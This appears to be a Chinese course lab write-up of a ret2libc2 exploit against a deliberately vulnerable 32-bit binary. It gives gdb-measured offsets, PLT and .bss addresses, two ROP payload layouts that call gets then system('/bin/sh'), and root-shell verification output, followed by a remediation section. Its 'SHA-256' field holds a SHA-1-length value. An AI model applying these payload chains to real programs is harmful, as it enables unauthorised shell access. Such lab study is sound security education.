# 实验 05 ret2libc2 记录

| 项目 | 记录 |
| --- | --- |
| 日期 | 2026 年 11 月 29 日 |
| 样本 | [experiments/05_ret2libc2/ret2libc2](../experiments/05_ret2libc2/ret2libc2) |
| SHA-256 | `83535a471d9ef90c3d5ff7f077944fb6021787a1` |
| 环境 | Ubuntu 24.04.5 LTS on WSL2，内核 6.6.87.2，glibc 2.39，GNU readelf 2.42，pwntools 4.15.1 |
| 利用脚本 | [experiments/05_ret2libc2/exp5.py](../experiments/05_ret2libc2/exp5.py) |
| 非交互验证 | [experiments/05_ret2libc2/verify.py](../experiments/05_ret2libc2/verify.py) |
| 原始证据 | [elf](../evidence/05_ret2libc2_elf.txt)、[偏移与地址](../evidence/05_ret2libc2_offset.txt)、[成功结果](../evidence/05_ret2libc2_shell.txt) |

## 结论

- 样本是 32 位 i386 **动态链接** ELF：`No PIE`、`Partial RELRO`、`No canary`、`NX enabled`（`GNU_STACK` 为 `RW`，栈不可执行）。
- 与 ret2libc1 的关键差异：二进制里 **没有 `/bin/sh`**（`strings` 只看到 `no_shell_QQ`）。`secure()` 里的 `system("no_shell_QQ")` 是干扰项，且 `main` 不调用 `secure`。
- 但 `system@plt`（`0x08048490`）和 `gets@plt`（`0x08048460`）都还在，且 `.bss` 中有 100 字节可写全局数组 `buf2`（`0x0804a080`）。
- 课件第 49–58 页思路：先用 `gets` 把 `/bin/sh` 写进可写位置，再让 `system` 以该位置为参数执行。
- 覆盖偏移 112（`0x70`）；payload 128 字节；三次验证均得到 `uid=0(root)` 的 shell。

## 保护机制与 ELF 观察

| 项目 | 实测证据 | 结论 |
| --- | --- | --- |
| 文件格式 | `ELF32`、小端、`Intel 80386`、动态链接、`INTERP=/lib/ld-linux.so.2`、带调试信息且未剥离 | 32 位动态链接样本 |
| 装载段 | `LOAD 0x08048000 R E 0x8c4`、`LOAD 0x08049f08 RW 0x1dc` | 代码段可执行；数据段只读不执行 |
| 栈 | `GNU_STACK … RW`，无 `E` | 栈不可执行 |
| NX | `checksec: NX enabled` | shellcode 路线失效 |
| PIE | `Type: EXEC`，`No PIE (0x8048000)` | 代码/rodata/plt 地址固定 |
| RELRO | 有 `GNU_RELRO`，无 `BIND_NOW`/`FLAGS` | Partial RELRO，`.bss` 可写 |
| Canary | `No canary found` | 无栈保护 |
| ASLR | `/proc/sys/kernel/randomize_va_space` 为 `2` | 非 PIE 代码/plt 地址不受影响 |
| 输入 | `main` 中直接调用 `gets@plt` | 无界读入是漏洞来源 |

动态符号与 PLT：

```text
UND gets@GLIBC_2.0          → gets@plt   = 0x08048460
UND puts@GLIBC_2.0          → puts@plt   = 0x08048480
UND system@GLIBC_2.0        → system@plt = 0x08048490
```

可写目标 `buf2`：`.bss` 段 `0x0804a040–0x0804a0e4`，`buf2` 是其中的 100 字节全局数组（`0x0804a080`），`gdb info address buf2` 确认是静态存储。

## 输入路径与覆盖偏移

`main`（完整反汇编见 elf 证据）：

```text
0804869b: mov    DWORD PTR [esp],0x8048770
080486a2: call   puts@plt            ; "Something surprise here, but I don't think it will work."
080486a7: mov    DWORD PTR [esp],0x80487a9
080486ae: call   printf@plt          ; "What do you think ?"
080486b3: lea    eax,[esp+0x1c]      ; buf
080486b7: mov    [esp],eax
080486ba: call   gets@plt            ; 无界读入
080486bf: mov    eax,0x0
080486c4: leave
080486c5: ret
```

在 `call gets@plt` 前（`0x080486ba`）下断点，gdb 实测 `buf=0xffffd26c`、`ebp=0xffffd2d8`，`ebp+4-buf = 0x70 = 112`。

关键地址：

| 内容 | 地址 | 说明 |
| --- | --- | --- |
| `gets@plt` | `0x08048460` | 把字符串写入指定地址 |
| `system@plt` | `0x08048490` | 执行字符串 |
| `buf2` | `0x0804a080` | `.bss`，可写，作为 `/bin/sh` 落点 |
| `pop ebx ; ret` | `0x0804843d` | 方案 1 用于清理 gets 参数 |
| 纯 `ret` | `0x08048426` | 备选 |

## 利用思路与栈帧构造

ret2libc1 里 `/bin/sh` 是现成的，这里没有，所以要自己"造"一个：`gets(buf2)` 把 `/bin/sh` 写进 `buf2`，然后 `system(buf2)`。

课件给出两种覆盖方案：

- 方案 1（第 53 页）：`gets` 之后用 `pop ebx ; ret` 清理 gets 的参数，再进入 `system`：

  ```text
  [A×112][gets@plt][pop ebx;ret][buf2][system@plt][0xdeadbeef][buf2]
  ```

- 方案 2（第 56 页）：不加清理 gadget，让 `system` 直接复用 `gets` 的参数位置：

  ```text
  [A×112][gets@plt][system@plt][buf2][buf2]
  ```

本实验采用方案 2（更简洁），payload 128 字节。执行流与栈变化：

```text
1. main leave;ret
   eip = gets@plt, esp 指向 system@plt
2. gets 的参数 = [esp+4] = 第一个 buf2
   gets 读入一行 "/bin/sh", 写入 buf2
3. gets 返回 (ret 弹出 system@plt)
   eip = system@plt, esp 指向第一个 buf2
4. system 的参数 = [esp+4] = 第二个 buf2
   system("/bin/sh") 得到 shell
```

为什么需要**两个** buf2：`gets` 的返回地址（`system@plt`）被 `ret` 弹出后，`esp` 恰好停在"gets 参数"那个 word 上；`system` 按 cdecl 从 `[esp+4]` 取第一个参数，所以要在后面再摆一个 `buf2`。第一个是 `gets` 的写入目标，第二个是 `system` 的参数。

`gets` 本身不检查缓冲区大小，也不需要缓冲区可执行——只要可写可读即可（`system` 读字符串，不执行它）。

## 验证结果

`verify.py` 在 ASLR=2 时连续三次成功（完整输出见 shell 证据）：

```text
[*] payload = 128 bytes
PWNED
uid=0(root) gid=0(root) groups=0(root)
x86_64
/mnt/e/projects/BinarySecurityLab/experiments/05_ret2libc2
[verify] result = OK
```

shell 退出后进程回落到链尾（`buf2` 之后是非法内容），收到 `SIGSEGV`（证据中 `exit code -11`），属预期，不影响已经拿到的 shell。

## 与前后实验的关系

- ret2libc1：`/bin/sh` 在 rodata，直接 `system("/bin/sh")`。
- ret2libc2（本实验）：`/bin/sh` 被删，用 `gets` 现场写入 `buf2` 再 `system(buf2)`。
- ret2libc3：连 `system` 都会被删掉，需要先泄露 libc 基地址，再从 libc 里找 `system` 和 `/bin/sh`。

## 防护与修复

- 根因是 `gets` 无边界检查，应改用 `fgets` 并处理超长输入、读取失败与换行。
- NX 已使栈不可执行，但 ret2libc2 全程跳的是 libc 合法代码，NX 无法阻止；关键仍是消除无界读入。
- Canary 可在返回地址被改写前检测溢出；PIE 会让 `system@plt`、`buf2` 与 gadget 地址随机化；Full RELRO 让 GOT 只读。
- 减小攻击面：不要保留仅用于演示的 `system` 引用与可写的全局缓冲区；实际工程中应避免把 `gets` 这类危险函数与 `system` 组合暴露在同一程序里。

## 截图与演示证据

| 截图 | 保留的输出 | 建议图注 |
| --- | --- | --- |
| 图 1 | `file`、`checksec` | ret2libc2 动态链接与保护机制（NX、No PIE、No canary） |
| 图 2 | `strings -tx` 显示 `no_shell_QQ` 且无 `/bin/sh` | 与 ret2libc1 的关键差异 |
| 图 3 | `objdump -d -j .plt` 中的 `gets@plt`、`system@plt`，以及 `gdb info address buf2` | 三个利用要素的地址 |
| 图 4 | gdb 断点处 `offset = 0x70` | 覆盖偏移 112 |
| 图 5 | `verify.py` 输出 `uid=0(root)` | ret2libc2 利用成功 |

## 参考

- 课件第 49–58 页：ret2libc2 难度升级、两种覆盖方案、Exp 代码与利用结果。
- 基础 ROP 教程（课件第 4 页）：<https://ctf-wiki.org/pwn/linux/user-mode/stackoverflow/x86/basic-rop/>。
- cdecl 调用约定与 `system` 栈帧：课件第 45 页。
